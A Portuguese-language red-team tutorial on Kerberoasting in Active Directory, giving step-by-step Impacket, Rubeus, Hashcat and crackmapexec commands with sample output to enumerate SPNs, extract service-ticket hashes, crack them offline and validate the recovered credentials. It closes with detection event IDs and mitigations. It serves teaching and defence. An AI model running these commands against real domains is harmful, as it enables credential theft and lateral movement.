---
title: "Kerberoasting — Extraindo Credenciais de Service Accounts no Active Directory"
date: 2026-12-29
description: "Como solicitar tickets de serviço Kerberos (TGS) de contas com SPN e crackear offline os hashes RC4 para recuperar senhas de service accounts em ambientes Active Directory."
category: lateral
os: [windows]
difficulty: medium
mitre_tactic: TA0006
mitre_technique: T1558.003
tags: [kerberoasting, kerberos, active-directory, spn, impacket, hashcat]
status: published
lang: pt
readingTime: 11
---

<div class="callout callout-danger">
  <div class="callout-title">☠ APENAS PARA USO AUTORIZADO</div>
  <div class="callout-body">
    Todo o conteúdo abaixo destina-se exclusivamente a laboratórios próprios ou
    a engajamentos de Red Team com autorização por escrito. Atacar domínios de
    terceiros é crime. Domínios, IPs, SPNs e credenciais aqui são fictícios
    (sufixo EXEMPLO) e pertencem à rede de laboratório 10.0.50.0/24.
  </div>
</div>

## O que é Kerberoasting?

**Kerberoasting** é uma técnica de pós-exploração em ambientes **Active Directory** que permite recuperar as senhas de **service accounts** sem privilégios administrativos. Basta uma conta de domínio válida — qualquer usuário autenticado.

O ataque explora uma característica de design do protocolo **Kerberos**: qualquer usuário autenticado pode solicitar um **ticket de serviço (TGS-REP)** para qualquer conta que possua um **Service Principal Name (SPN)** registrado. Parte desse ticket é cifrada com o hash NTLM da senha da service account. Como a validação acontece apenas quando o ticket é apresentado ao serviço, o atacante leva o material cifrado para **cracking offline** — sem gerar tráfego de autenticação suspeito contra o alvo.

## Por que isso funciona?

O fluxo relevante do Kerberos é o seguinte:

1. O usuário já possui um **TGT** (Ticket Granting Ticket) após o logon.
2. Ele solicita ao **KDC** (o Domain Controller) um **TGS** para o SPN desejado via mensagem `TGS-REQ`.
3. O KDC responde com um `TGS-REP` contendo uma porção cifrada com o **hash da senha da service account** dona do SPN.
4. Normalmente só o serviço poderia decifrar essa parte — mas o atacante não precisa decifrá-la online: basta levá-la para quebra offline.

Service accounts costumam ter senhas longas porém **estáticas, antigas e definidas manualmente** por administradores, o que as torna alvos realistas para ataques de dicionário. Pior: se o DC aceitar o tipo de criptografia legado **RC4-HMAC (etype 23)**, o hash resultante é muito mais rápido de crackear que AES.

## Lab Setup

| Componente | Valor (EXEMPLO) |
|---|---|
| Domínio | `CORP.LOCAL` |
| Domain Controller | `10.0.50.10` (DC01) |
| Host de ataque (Kali) | `10.0.50.50` |
| Conta de domínio comum | `jsilva.EXEMPLO` / `Verao2026!EXEMPLO` |
| Service account alvo | `svc_sql` (SPN `MSSQLSvc/db01.corp.local:1433`) |

> Monte o laboratório com uma VM Windows Server como DC e um ou dois membros de domínio. Crie `svc_sql` com uma senha fraca de propósito para validar o fluxo completo.

## Etapa 1 — Enumerando SPNs

Com qualquer credencial de domínio já é possível listar contas com SPN. Via **Impacket GetUserSPNs**, a partir do Kali:

```bash
# Lista todas as contas com SPN registrado no domínio
GetUserSPNs.py CORP.LOCAL/jsilva:'Verao2026!EXEMPLO' -dc-ip 10.0.50.10

# Saída (recorte):
# ServicePrincipalName            Name     MemberOf           PasswordLastSet
# MSSQLSvc/db01.corp.local:1433   svc_sql  Domain Users       2023-04-12 09:11:03
# HTTP/intranet.corp.local        svc_web  Domain Users       2022-11-30 15:40:22
```

Internamente, isso consulta o LDAP do DC filtrando por `servicePrincipalName=*`. Também é possível fazê-lo de dentro do Windows, sem ferramentas externas:

```powershell
# Enumeração nativa via .NET (sem binários de terceiros)
setspn -T CORP.LOCAL -Q */*
```

## Etapa 2 — Requisitando e extraindo os tickets

O parâmetro `-request` faz o Impacket solicitar o TGS e já devolver o hash no formato do Hashcat:

```bash
# Solicita o TGS e grava os hashes em arquivo
GetUserSPNs.py CORP.LOCAL/jsilva:'Verao2026!EXEMPLO' \
  -dc-ip 10.0.50.10 \
  -request \
  -outputfile kerberoast_hashes.txt

# Para focar em uma única conta:
GetUserSPNs.py CORP.LOCAL/jsilva:'Verao2026!EXEMPLO' \
  -dc-ip 10.0.50.10 \
  -request-user svc_sql
```

O hash extraído tem o formato `$krb5tgs$23$*...`, onde `23` indica **RC4-HMAC**:

```text
$krb5tgs$23$*svc_sql$CORP.LOCAL$MSSQLSvc/db01.corp.local:1433*$a1b2...EXEMPLO...9f
```

Se preferir operar de dentro do domínio com PowerShell, o módulo **Rubeus** faz o mesmo e permite priorizar RC4:

```powershell
# Solicita tickets apenas em RC4 (mais fácil de crackear) e grava em arquivo
Rubeus.exe kerberoast /rc4opsec /outfile:C:\temp\hashes.txt
```

## Etapa 3 — Cracking offline

Toda a quebra acontece na máquina do atacante, sem tocar no DC. O modo **13100** do Hashcat corresponde a `Kerberos 5 TGS-REP etype 23`:

```bash
# Ataque de dicionário com regras
hashcat -m 13100 kerberoast_hashes.txt rockyou.txt -r rules/best64.rule

# Saída em caso de sucesso:
# $krb5tgs$23$*svc_sql$...:Verao2026!EXEMPLO
```

Para AES (`etype 17/18`), use os modos **19600** (AES128) ou **19700** (AES256) — a quebra é ordens de magnitude mais lenta, por isso os atacantes preferem forçar RC4.

## Etapa 4 — Usando a credencial recuperada

Com a senha em texto claro da service account, o atacante tem acesso aos serviços sob aquele SPN e pode pivotar lateralmente. Se `svc_sql` for membro de grupos privilegiados, o impacto cresce:

```bash
# Valida a credencial recuperada na rede
crackmapexec smb 10.0.50.0/24 -u svc_sql -p 'Verao2026!EXEMPLO'

# Verifica pertencimento a grupos sensíveis
GetUserSPNs.py CORP.LOCAL/svc_sql:'Verao2026!EXEMPLO' -dc-ip 10.0.50.10
```

## Detecção & Mitigação

Service accounts raramente solicitam tickets para si mesmas em volume, então o padrão de acesso do Kerberoasting é detectável.

| Indicador | Event ID / Fonte | Descrição |
|---|---|---|
| Pico de requisições TGS | 4769 | Muitos `TGS-REQ` de um único usuário em curto intervalo |
| Uso de RC4 em TGS | 4769 (`Ticket Encryption Type 0x17`) | Downgrade para RC4 num domínio que suporta AES |
| Enumeração de SPN | 4662 / LDAP logs | Consultas LDAP amplas por `servicePrincipalName` |
| Falha de serviço após troca | 4625 / app logs | Senha de service account alterada quebra integrações mal mapeadas |

Correções recomendadas:

- **gMSA / dMSA** — use *Group Managed Service Accounts*, com senhas de 120+ caracteres rotacionadas automaticamente pelo AD, inviáveis para cracking.
- **Desabilitar RC4** — force AES via GPO (`msDS-SupportedEncryptionTypes`) e remova o suporte a RC4 no domínio.
- **Senhas fortes e longas** onde gMSA não for possível (25+ caracteres aleatórios).
- **Least privilege** — nunca coloque service accounts em `Domain Admins`; audite SPNs órfãos.
- **Monitore o Event ID 4769** com foco em volume e no tipo de criptografia solicitado.

## Resumo

| Item | Detalhe |
|---|---|
| Objetivo | Recuperar senhas de service accounts com SPN |
| Pré-requisito | Uma conta de domínio válida (sem privilégio) |
| Técnica MITRE | T1558.003 (Steal or Forge Kerberos Tickets: Kerberoasting) |
| Ferramentas | GetUserSPNs.py (Impacket), Rubeus, Hashcat |
| Ponto fraco explorado | TGS cifrado com hash da senha + RC4 legado |
| Mitigação principal | gMSA + desabilitar RC4 + least privilege |

<div class="callout callout-danger">
  <div class="callout-title">☠ Aviso Legal</div>
  <div class="callout-body">
    Este material é educacional e voltado para defesa. Use exclusivamente em
    sistemas próprios ou com autorização formal por escrito. A KBM Security não
    se responsabiliza pelo uso indevido das técnicas aqui descritas.
  </div>
</div>
